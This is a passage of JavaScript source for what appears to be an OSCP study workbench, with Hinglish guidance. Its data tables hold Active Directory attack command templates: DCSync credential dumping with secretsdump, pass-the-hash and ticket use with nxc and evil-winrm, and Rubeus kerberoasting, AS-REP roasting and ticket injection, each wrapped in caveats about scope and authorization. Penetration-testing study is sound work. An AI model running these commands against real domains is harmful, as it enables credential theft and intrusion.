nxc ldap "$DC_IP" -u "$EDGE_TARGET" -H "$GMSA_HASH" -d "$DOMAIN"
# Phir sirf wahi host/service test karo jo SPN ya graph support kare.`,rollback:`unset GMSA_HASH
# AD ke liye read-only hai; apne evidence plan ke hisaab se plaintext/hash copies surakshit rakho ya hata do.`,caveat:'Hash haath me hone se identity prove hoti hai, ye nahi ki useful access kahan hai. SPNs aur graph relationships agli service tay karte hain.'},
 {id:'dcsync',label:'DCSync → domain',target:'Domain',risk:'medium',summary:'DCSync replication rights se banta hai. Zyada bada collection sochne se pehle sirf wahi account dump karo jo proven next step ke liye chahiye.',prereq:`Confirm karo BloodHound ne DCSync exact domain par GetChanges aur GetChangesAll dono se banaya hai.
Current source credential aur DC identity confirm karo.
Pehle DCSYNC_USER ko ek justified account par set karo.`,read:`# BloodHound me DCSync edge ki composition/source dekho.
bloodyAD -H "$DC" -i "$DC_IP" -d "$DOMAIN" -u "$AUTH_USER" -p "$AUTH_PASS" get object "$DOMAIN" --attr distinguishedName`,action:`export DCSYNC_USER='Administrator'
impacket-secretsdump -just-dc-user "$DCSYNC_USER" -dc-ip "$DC_IP" -outputfile "dcsync-$DCSYNC_USER" "$DOMAIN/$AUTH_USER@$DC"`,verify:`ls -l "dcsync-$DCSYNC_USER"*
# Diye gaye material me se sirf zaroori hissa ek justified service par validate karo.`,rollback:`unset DCSYNC_USER
# DCSync AD ke liye read-only hai. Output surakshit rakho; report ke liye zaroori evidence delete mat karo.`,caveat:'Credential material bahut sensitive hai. Targeted collection se error aur clutter kam hota hai; replication rights aur current authentication ab bhi asli hone chahiye.'}
];

const CREDENTIAL_ROUTE_PLANS=[
 {id:'domain-password',label:'Domain password',kind:'DOMAIN',prereq:'DOMAIN, USER, source, lockout risk, target IP/FQDN, DNS/time aur exposed SMB/LDAP service confirm karo.',proof:`nxc smb "$TARGET_HOST" -u "$USER" -p "$PASS" -d "$DOMAIN"
smbclient -L "//$IP/" -U "$DOMAIN/$USER"`,next:`nxc smb "$TARGET_HOST" -u "$USER" -p "$PASS" -d "$DOMAIN" --shares
nxc ldap "$DC_IP" -u "$USER" -p "$PASS" -d "$DOMAIN"`,success:'[+] ya successful native listing sirf authentication/read access prove karta hai. Pwn3d! ya successful authorized action alag evidence hai.',fallback:'Domain/user format, DNS aur time theek karo; ek native SMB/LDAP request karo. Ek protocol ke mana karne ko “bad password” mat samjho.',close:'Host + protocol + account scope record karo; kaam khatm hone par PASS unset karo.'},
 {id:'local-password',label:'Local/SAM password',kind:'EK HOST',prereq:'Account ko ek exact Windows host se map karo. Lockout risk confirm karo aur domain mat do.',proof:`nxc smb "$TARGET_HOST" -u "$LOCAL_USER" -p "$PASS" --local-auth`,next:`nxc smb "$TARGET_HOST" -u "$LOCAL_USER" -p "$PASS" --local-auth --shares
# Sirf tab jab WinRM exposed ho aur account authorized ho:
evil-winrm -i "$TARGET_HOST" -u "$LOCAL_USER" -p "$PASS"`,success:'Successful local authentication sirf isi host ke liye hai. Isse na domain identity prove hoti hai, na remote-administrator rights.',fallback:'Hostname/SAM account confirm karo aur usi host ke liye native client ek baar try karo. Lockout/account-state errors par ruko.',close:'Reuse ka evidence hue bina local password dusre hosts par mat failao; PASS unset karo.'},
 {id:'nt-hash',label:'NTLM / NT hash',kind:'LOCAL YA DOMAIN',prereq:'Pehchano ki principal local hai ya domain, NT half bilkul waise hi rakho; confirm karo ki selected protocol pass-the-hash support karta hai.',proof:`# Domain account ke liye:
nxc smb "$TARGET_HOST" -u "$USER" -H "$NTHASH" -d "$DOMAIN"
# Iske badle local account ke liye:
nxc smb "$TARGET_HOST" -u "$USER" -H "$NTHASH" --local-auth`,next:`nxc smb "$TARGET_HOST" -u "$USER" -H "$NTHASH" -d "$DOMAIN" --shares
# Agar 5985/5986 exposed hai aur authorization expected hai:
evil-winrm -i "$TARGET_HOST" -u "$USER" -H "$NTHASH"`,success:'NTLM accept ho gaya, isse is service par ye identity prove hoti hai. Iska matlab WinRM/RDP access ya administrative execution nahi hai.',fallback:'LM:NT vs NT-only format, local/domain mode aur NTLM policy check karo. Ek exact Impacket/native protocol client try karo.',close:'Hash ko secret ki tarah rakho, validated host/protocol record karo, phir NTHASH unset karo.'},
 {id:'ccache',label:'Kerberos ccache/kirbi',kind:'TICKET',prereq:'Zaroorat ho to kirbi convert karo. Principal, realm, ticket times/service, DNS, domain time aur target FQDN confirm karo; Kerberos name-sensitive hai.',proof:`export KRB5CCNAME='/absolute/path/user.ccache'
klist
nxc smb "$HOST_FQDN" --use-kcache`,next:`impacket-smbclient -k -no-pass "$DOMAIN/$USER@$HOST_FQDN"
# Administrative path sirf tab jab alag se prove ho:
impacket-wmiexec -k -no-pass "$DOMAIN/$USER@$HOST_FQDN"`,success:'Cache me sirf TGT ya service-limited ticket ho sakta hai. klist aur ek matching FQDN/service request se tay hoga ki ye asal me kya kar sakta hai.',fallback:'Tools badalne se pehle FQDN/SPN, realm, DNS, time ya ticket expiry theek karo. Matching Impacket client ke saath -k -no-pass use karo.',close:'Ticket ka identity context rename karke mat hatao. Cache safe rakho, phir KRB5CCNAME unset karo.'},
 {id:'certificate',label:'PFX / PEM certificate',kind:'CERTIFICATE',prereq:'Certificate identity/UPN, matching private key, optional PFX password, target FQDN/IP, DNS aur time confirm karo.',proof:`# PFX:
nxc smb "$HOST_FQDN" -u "$USER" --pfx-cert "$PFX" --pfx-pass "$PFX_PASS"
# Iske badle PEM pair ke liye:
nxc smb "$HOST_FQDN" -u "$USER" --pem-cert "$CERT_PEM" --pem-key "$KEY_PEM"`,next:`# Independent PKINIT client fallback / ticket + hash output ke liye:
certipy auth -pfx "$PFX" -dc-ip "$DC_IP"
klist`,success:'Successful certificate authentication se mapped AD identity pakki hoti hai aur ccache ban sakta hai. Isse khud target host par rights prove nahi hote.',fallback:'Certificate subject/SAN/EKU, key match, account mapping, CA/PKINIT, DNS aur time dekho; phir exact version syntax ke liye installed -h chalao.',close:'PFX/key aur generated cache/hash safe rakho. Kaam khatm hone par certificate/password variables unset karo.'},
 {id:'aes-key',label:'Kerberos AES key',kind:'PRINCIPAL KEY',prereq:'Exact account, realm aur value AES128 hai ya AES256 ye confirm karo. Ye NT hash nahi hai.',proof:`impacket-getTGT "$DOMAIN/$USER" -aesKey "$AES_KEY" -dc-ip "$DC_IP"
export KRB5CCNAME="$(pwd)/$USER.ccache"
klist`,next:`nxc smb "$HOST_FQDN" --use-kcache
impacket-smbclient -k -no-pass "$DOMAIN/$USER@$HOST_FQDN"`,success:'Mila hua TGT key/account pairing prove karta hai. Service access ab bhi SPN, reachability, account rights aur target policy par depend karta hai.',fallback:'Key length/account/realm, DC FQDN/IP aur time check karo. Key reformat karne se pehle local getTGT -h padho.',close:'Key aur ccache safe rakho; AES_KEY aur KRB5CCNAME unset karo.'},
 {id:'laps',label:'LAPS local-admin password',kind:'EK COMPUTER',prereq:'LAPS value ko exact computer object/hostname se map karo aur managed local administrator account pehchano.',proof:`nxc smb "$TARGET_HOST" -u "$LOCAL_ADMIN" -p "$LAPS_PASS" --local-auth`,next:`nxc smb "$TARGET_HOST" -u "$LOCAL_ADMIN" -p "$LAPS_PASS" --local-auth --shares
# Remote shell sirf tab use karo jab exposed aur authorized ho:
evil-winrm -i "$TARGET_HOST" -u "$LOCAL_ADMIN" -p "$LAPS_PASS"`,success:'Password sirf mapped computer aur local identity ke liye hai. Authentication aur administrative execution alag-alag check karne padte hain.',fallback:'Computer mapping, password freshness aur local username dobara confirm karo. Domain mode par mat jao aur dusri machines par reuse mat karo.',close:'Computer/account mapping record karo, secret safe rakho aur LAPS_PASS unset karo.'},
 {id:'gmsa',label:'gMSA NT hash',kind:'SERVICE IDENTITY',prereq:'Exact gMSA sAMAccountName (aksar $ par khatm hota hai), material source, SPNs aur ek host/service relationship confirm karo jo account ko useful banaye.',proof:`nxc smb "$HOST_FQDN" -u "$GMSA_USER" -H "$NTHASH" -d "$DOMAIN"`,next:`impacket-getTGT "$DOMAIN/$GMSA_USER" -hashes ":$NTHASH" -dc-ip "$DC_IP"
export KRB5CCNAME="$(pwd)/$GMSA_USER.ccache"
klist`,success:'Hash ek service identity prove karta hai, broad access nahi. Account ke SPNs, delegation aur graph relationships useful target batate hain.',fallback:'Trailing $, hash form, SPNs, DNS/time aur NTLM allowed hai ya nahi, ye check karo. SMB/NTLM sahi na baithe to ek Kerberos path validate karo.',close:'Hash/ticket safe rakho, exact relationship record karo, phir NTHASH aur KRB5CCNAME unset karo.'}
];

let adFastPathState=safeStoredRecord(STORE+'adFastPath',{});
let adEdgePlannerState=safeStoredRecord(STORE+'adEdgePlanner',{});
let credentialRouteState=safeStoredRecord(STORE+'credentialRoute',{});
const RUBEUS_ROUTE_PLANS=[
 {id:'session',label:'Maujooda Windows logon / tickets',kind:'READ-ONLY INVENTORY',why:'Naya material request ya inject karne se pehle jo ticket context pehle se hai wahi use karo.',commands:'klist\nRubeus.exe triage',success:'Ticket type, client/service principal, realm aur expiry pehchano. Agar maujooda session pehle se needed access prove karta hai to wahi se jaari rakho.',caution:'Ekmatra useful ticket cache blindly purge mat karo. triage sirf inventory hai — yahan Rubeus.exe dump mat jodo; dumping tickets nikaalta hai aur read-only nahi hai.'},
 {id:'usernames',label:'Confirmed usernames, password nahi',kind:'AS-REP CHECK',why:'Sirf wahi accounts roastable material dete hain jinki Kerberos pre-authentication disabled ho.',commands:'Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt',success:'Mila hua AS-REP hash evidence hai; sirf PREAUTH_REQUIRED nahi hai.',caution:'Sirf tab offline crack karo jab wajah saaf ho; user enumeration ko password spraying mat banao.'},
 {id:'spn',label:'Valid context + specific SPN/service account',kind:'TARGETED KERBEROAST',why:'Jab directory/BloodHound ne service account pehle se pehchan liya ho to andha collection karne ke bajaye known candidate chuno.',commands:'Rubeus.exe kerberoast /user:<TARGET_USER> /domain:<DOMAIN> /dc:<DC_FQDN> /format:hashcat /nowrap /outfile:kerb_hashes.txt',success:'Us account ke liye TGS hash milta hai jise tum chahte ho.',caution:'SPN ka matlab weak password nahi hai. Offline crack karo, aur fayda na dikhe to ruk jao.'},
 {id:'ntlm',label:'NTLM hash',kind:'ASKTGT / RC4',why:'Recovered NTLM material se TGT request karo, phir use sirf usi Windows logon session me inject karo jiske liye chahiye.',commands:'Rubeus.exe asktgt /user:<USER> /rc4:<NTLM> /domain:<DOMAIN> /dc:<DC_FQDN> /ptt\nklist',success:'klist is session me expected TGT dikhata hai.',caution:'Exact domain/DC/FQDN use karo aur time validate karo. Hash har service ke authorization ka proof nahi hai.'},
 {id:'aes',label:'AES256 Kerberos key',kind:'ASKTGT / AES',why:'Jab Kerberos-native key pehle se available ho to wahi use karo.',commands:'Rubeus.exe asktgt /user:<USER> /aes256:<AES256> /domain:<DOMAIN> /dc:<DC_FQDN> /ptt\nklist',success:'Expected TGT mila hai.',caution:'Galat realm/DC/time credential failure jaisa lag sakta hai; pehle KDC error decode karo.'},
 {id:'ticket',label:'.kirbi / base64 TGT ya TGS',kind:'PASS-THE-TICKET',why:'Current logon session me sirf wahi ticket inject karo jo asal me chahiye.',commands:'Rubeus.exe ptt /ticket:<KIRBI_OR_BASE64>\nklist',success:'Intended ticket klist me dikhta hai; agla exact FQDN/SPN test karo.',caution:'TGS service-specific hota hai. Successful import ka matlab nahi ki unrelated protocols chalenge.'},
 {id:'password',label:'Sirf username + password',kind:'PASSWORD — PROMPT USE KARO',why:'Jab Kali prompt se wahi kaam ho sakta hai to asli password save kiye hue command text ya process arguments me mat daalo.',commands:'impacket-getTGT "<DOMAIN>/<USER>" -dc-ip "<DC_IP>"\nexport KRB5CCNAME="$(pwd)/<USER>.ccache"\nklist',success:'Command me password store kiye bina ccache ban jata hai.',caution:'Agar Windows-local Rubeus zaroori ho to /password:<PASSWORD> sirf execution time par substitute karo; literal secret app/journal me kabhi save mat karo.'},
 {id:'delegation',label:'BloodHound delegation / S4U edge prove karta hai',kind:'PREREQUISITE-GATED',why:'S4U syntax exact account, delegation model, target SPN aur impersonate karne wale user par depend karta hai.',commands:'# Generic Rubeus s4u command guess mat karo.\n# Delegation/ACL workflow kholo aur pehle proven source account, SPN aur impersonated identity bharo.',success:'Graph/read-only checks exact delegation path ke har required input ko prove karte hain.',caution:'Galat SPN/FQDN ya delegation type misleading failures deta hai. Command proven edge se banao, yaad se nahi.'}
];
let rubeusRouteState=safeStoredRecord(STORE+'rubeusRoute',{});
function saveAdFastPath(){safeStoreSet(STORE+'adFastPath',JSON.stringify(adFastPathState));v9Dirty=true}
function saveAdEdgePlanner(){safeStoreSet(STORE+'adEdgePlanner',JSON.stringify(adEdgePlannerState));v9Dirty=true}
function saveCredentialRoute(){safeStoreSet(STORE+'credentialRoute',JSON.stringify(credentialRouteState));v9Dirty=true}
function saveRubeusRoute(){safeStoreSet(STORE+'rubeusRoute',JSON.stringify(rubeusRouteState));v9Dirty=true}
function renderAdFastPath(){
 const key=adStrategyKey(),state=adFastPathState[key]||{};
 $$('.adFastCheck').forEach(x=>{x.checked=!!state[x.dataset.step];x.closest('.adFastStep')?.classList.toggle('done',x.checked)});
 const done=AD_FAST_STEPS.filter(id=>state[id]).length,metric=$('#adFastDone');if(metric){metric.textContent=`${done}/${AD_FAST_STEPS.length}`;metric.className='adEdgeRisk '+(done===AD_FAST_STEPS.length?'low':'medium')}
}
function edgePlanText(p){return `${p.label} — ${p.target}\nRisk: ${p.risk.toUpperCase()}\n\nKYUN\n${p.summary}\n\nPEHLE YE CHAHIYE (PREREQUISITES)\n${p.prereq}\n\nREAD-ONLY PROOF\n${p.read}\n\nMINIMUM ACTION\n${p.action}\n\nVERIFY KARO\n${p.verify}\n\nROLLBACK / BAND KARO\n${p.rollback}\n\nSAVDHANI\n${p.caveat}`}
function renderAdEdgePlanner(){
 const select=$('#adEdgeSelect'),box=$('#adEdgePlanner');if(!select||!box)return;
 if(!select.options.length)select.innerHTML=AD_EDGE_PLANS.map(p=>`<option value="${esc(p.id)}">${esc(p.label)}</option>`).join('');
 const key=adStrategyKey(),saved=adEdgePlannerState[key];if(saved&&AD_EDGE_PLANS.some(p=>p.id===saved))select.value=saved;
 const p=AD_EDGE_PLANS.find(x=>x.id===select.value)||AD_EDGE_PLANS[0];select.value=p.id;
 box.className='adEdgePlanner risk-'+p.risk;
 const blocks=[['Pehle ye chahiye (Prerequisites)',p.prereq],['Read-only proof',p.read],['Minimum action',p.action],['Result verify karo',p.verify],['Rollback / band karo',p.rollback]];
 box.innerHTML=`<div class="row" style="justify-content:space-between;align-items:flex-start"><div><h3 style="margin:0">${esc(p.label)} <span class="chip">${esc(p.target)}</span></h3><div class="muted">${esc(p.summary)}</div></div><span class="adEdgeRisk ${esc(p.risk)}">${esc(p.risk.toUpperCase())} RISK</span></div><div class="adEdgePlanGrid">${blocks.map(([h,v])=>`<div class="adEdgePlanBlock"><h3>${esc(h)}</h3><pre>${esc(v)}</pre></div>`).join('')}<div class="adEdgePlanBlock"><h3>Savdhani</h3><div>${esc(p.caveat)}</div></div></div>`;
}
function credentialRoutePlanText(p){return `${p.label} — ${p.kind}\n\nPEHLE YE CHAHIYE (PREREQUISITES)\n${p.prereq}\n\nPEHLA EK-HOST PROOF\n${p.proof}\n\nAGLA SIRF JUSTIFIED HO TO\n${p.next}\n\nMATLAB\n${p.success}\n\nAGAR FAIL HO\n${p.fallback}\n\nBAND KARO\n${p.close}`}
function renderCredentialRoute(){
 const select=$('#credentialRouteSelect'),box=$('#credentialRoutePlan');if(!select||!box)return;
 if(!select.options.length)select.innerHTML=CREDENTIAL_ROUTE_PLANS.map(p=>`<option value="${esc(p.id)}">${esc(p.label)}</option>`).join('');
 const key=adStrategyKey(),saved=credentialRouteState[key];select.value=CREDENTIAL_ROUTE_PLANS.some(p=>p.id===saved)?saved:CREDENTIAL_ROUTE_PLANS[0].id;
 const p=CREDENTIAL_ROUTE_PLANS.find(x=>x.id===select.value)||CREDENTIAL_ROUTE_PLANS[0];
 const blocks=[['Pehle ye chahiye (Prerequisites)',p.prereq],['Pehla ek-host proof',p.proof],['Agla step sirf tab, jab wajah saaf ho',p.next],['Matlab',p.success],['Agar fail ho',p.fallback],['Band karo',p.close]];
 box.innerHTML=blocks.map(([h,v],i)=>`<div class="credentialRouteBlock ${i===4?'credentialRouteCaution':''}"><h3>${esc(h)}</h3>${i===1||i===2?`<pre>${esc(v)}</pre>`:`<div>${esc(v)}</div>`}</div>`).join('');
}
function rubeusRoutePlanText(p){return `${p.label} — ${p.kind}\n\nKYUN\n${p.why}\n\nCOMMAND / PLAN\n${p.commands}\n\nSUCCESS KA MATLAB\n${p.success}\n\nSAVDHANI\n${p.caution}`}
function renderRubeusRoute(){
 const select=$('#rubeusRouteSelect'),box=$('#rubeusRoutePlan');if(!select||!box)return;
 if(!select.options.length)select.innerHTML=RUBEUS_ROUTE_PLANS.map(p=>`<option value="${esc(p.id)}">${esc(p.label)}</option>`).join('');
 const key=adStrategyKey(),saved=rubeusRouteState[key];select.value=RUBEUS_ROUTE_PLANS.some(p=>p.id===saved)?saved:RUBEUS_ROUTE_PLANS[0].id;
 const p=RUBEUS_ROUTE_PLANS.find(x=>x.id===select.value)||RUBEUS_ROUTE_PLANS[0];
 const blocks=[['Ye route kyun',p.why],['Command / plan',p.commands],['Success ka matlab',p.success],['Savdhani',p.caution]];
 box.innerHTML=blocks.map(([title,v],i)=>`<div class="credentialRouteBlock ${i===3?'credentialRouteCaution':''}"><h3>${esc(title)}</h3>${i===1?`<pre>${esc(v)}</pre>`:`<div>${esc(v)}</div>`}</div>`).join('');
}

function adStrategyKey(){const s=$('#adStrategyTarget');return s?.value||activeTargetId||'__unassigned__'}

/* Event bindings for the AD tools (elements live in adStrategyView). */
$$('.adFastCopy').forEach(b=>b.onclick=async()=>{const pre=b.closest('.adFastStep')?.querySelector('pre');if(pre)await guardedCopyText(sanitizeUnicode(pre.textContent),'AD fast-path command',null,{allowPlaceholders:true,statusEl:b})});
$$('.adFastCheck').forEach(x=>x.onchange=()=>{const k=adStrategyKey();adFastPathState[k]=adFastPathState[k]||{};adFastPathState[k][x.dataset.step]=x.checked;saveAdFastPath();renderAdFastPath()});
$('#adFastReset').onclick=()=>{const k=adStrategyKey();if(confirm('Is target ke liye chaar-step AD fast path reset karun?')){delete adFastPathState[k];saveAdFastPath();renderAdFastPath()}};
$('#adEdgeSelect').onchange=()=>{adEdgePlannerState[adStrategyKey()]=$('#adEdgeSelect').value;saveAdEdgePlanner();renderAdEdgePlanner()};
$('#adEdgeCopyPlan').onclick=async()=>{const p=AD_EDGE_PLANS.find(x=>x.id===$('#adEdgeSelect').value);if(p)await guardedCopyText(sanitizeUnicode(edgePlanText(p)),'AD edge plan',null,{allowPlaceholders:true,statusEl:$('#adEdgeCopyPlan')})};
$('#adEdgeOpenRef').onclick=()=>openRef('ref-9-6b-v19-bloodhound-edge-execution-desk');
$('#credentialRouteSelect').onchange=()=>{credentialRouteState[adStrategyKey()]=$('#credentialRouteSelect').value;saveCredentialRoute();renderCredentialRoute()};
$('#credentialRouteCopy').onclick=async()=>{const p=CREDENTIAL_ROUTE_PLANS.find(x=>x.id===$('#credentialRouteSelect').value);if(p)await guardedCopyText(sanitizeUnicode(credentialRoutePlanText(p)),'Credential route plan',null,{allowPlaceholders:true,statusEl:$('#credentialRouteCopy')})};
$('#credentialRouteOpenRef').onclick=()=>openRef('ref-9-6c-v19-credential-material-router');
$('#rubeusRouteSelect').onchange=()=>{rubeusRouteState[adStrategyKey()]=$('#rubeusRouteSelect').value;saveRubeusRoute();renderRubeusRoute()};
$('#rubeusRouteCopy').onclick=async()=>{const p=RUBEUS_ROUTE_PLANS.find(x=>x.id===$('#rubeusRouteSelect').value);if(p)await guardedCopyText(sanitizeUnicode(rubeusRoutePlanText(p)),'Rubeus route plan',null,{allowPlaceholders:true,statusEl:$('#rubeusRouteCopy')})};
$('#rubeusRouteOpenRef').onclick=()=>openRef('ref-9-4a-rubeus-material-router');
$$('.ruleLockCheck').forEach(x=>x.onchange=()=>{examRuleLockState[x.dataset.rule]=x.checked;saveExamRuleLock();renderExamRuleLock()});
$('#ruleLockReset').onclick=()=>{if(confirm('Exam rules lock reset karun?')){examRuleLockState={};saveExamRuleLock();renderExamRuleLock()}};
$('#adFailureAnalyze').onclick=renderAdFailureDecoder;
$('#adFailureClear').onclick=()=>{$('#adFailureInput').value='';renderAdFailureDecoder();$('#adFailureInput').focus()};

/* Session backup: AD workbench state, chained after the Windows/Linux wrappers. */
const adWorkbenchSessionBase=sessionPayload;sessionPayload=function(includeSecrets=false){const o=adWorkbenchSessionBase(includeSecrets);o.adFastPathState=adFastPathState;o.adEdgePlannerState=adEdgePlannerState;o.credentialRouteState=credentialRouteState;o.rubeusRouteState=rubeusRouteState;return o};
const adWorkbenchRestoreBase=restoreV9Payload;restoreV9Payload=function(o){if(o?.adFastPathState&&typeof o.adFastPathState==='object')adFastPathState=o.adFastPathState;if(o?.adEdgePlannerState&&typeof o.adEdgePlannerState==='object')adEdgePlannerState=o.adEdgePlannerState;if(o?.credentialRouteState&&typeof o.credentialRouteState==='object')credentialRouteState=o.credentialRouteState;if(plainRecord(o?.rubeusRouteState))rubeusRouteState=o.rubeusRouteState;adWorkbenchRestoreBase(o);saveAdFastPath();saveAdEdgePlanner();saveCredentialRoute();saveRubeusRoute();renderAdFastPath();renderAdEdgePlanner();renderCredentialRoute();renderRubeusRoute()};

/* Handle for the unified AD hub: read-only access to the AD planners/routers. */
window.OSCP_AD_WORKBENCH={edgePlans:AD_EDGE_PLANS,credentialRoutes:CREDENTIAL_ROUTE_PLANS,rubeusRoutes:RUBEUS_ROUTE_PLANS,fastSteps:AD_FAST_STEPS,classifyAdFailure,renderAdFailureDecoder,renderAdFastPath,renderAdEdgePlanner,renderCredentialRoute,renderRubeusRoute,edgePlanText,credentialRoutePlanText,rubeusRoutePlanText};

try{V16_SELF_TESTS.push(
 ['AD edge plans complete',()=>[AD_EDGE_PLANS.length>=14&&AD_EDGE_PLANS.every(p=>['id','label','target','risk','summary','prereq','read','action','verify','rollback','caveat'].every(k=>String(p[k]||'').trim())),`${AD_EDGE_PLANS.length} plans`]],
 ['AD fast path target state',()=>[AD_FAST_STEPS.length===4&&typeof renderAdFastPath==='function','4 target-aware steps']],
 ['Credential router complete',()=>[CREDENTIAL_ROUTE_PLANS.length===8&&CREDENTIAL_ROUTE_PLANS.every(p=>['id','label','kind','prereq','proof','next','success','fallback','close'].every(k=>String(p[k]||'').trim())),'8 material types']],
 ['Rubeus material router is complete and secret-safe',()=>{const txt=RUBEUS_ROUTE_PLANS.map(r=>rubeusRoutePlanText(r)).join('\n');return[RUBEUS_ROUTE_PLANS.length===8&&RUBEUS_ROUTE_PLANS.every(p=>['id','label','kind','why','commands','success','caution'].every(k=>String(p[k]||'').trim()))&&!txt.includes('/password:pass')&&txt.includes('/rc4:<NTLM>')&&txt.includes('/aes256:<AES256>')&&txt.includes('ptt /ticket:<KIRBI_OR_BASE64>'),'8 routes · no literal password example']}],
 ['Mutation rollback warnings',()=>[AD_EDGE_PLANS.find(p=>p.id==='force-password').rollback.includes('KOI SAFE GENERIC ROLLBACK NAHI')&&AD_EDGE_PLANS.find(p=>p.id==='rbcd').rollback.includes('flush kabhi use mat karo'),'irreversible+RBCD guarded']]
)}catch(e){}

renderAdFastPath();renderAdEdgePlanner();renderCredentialRoute();renderRubeusRoute();
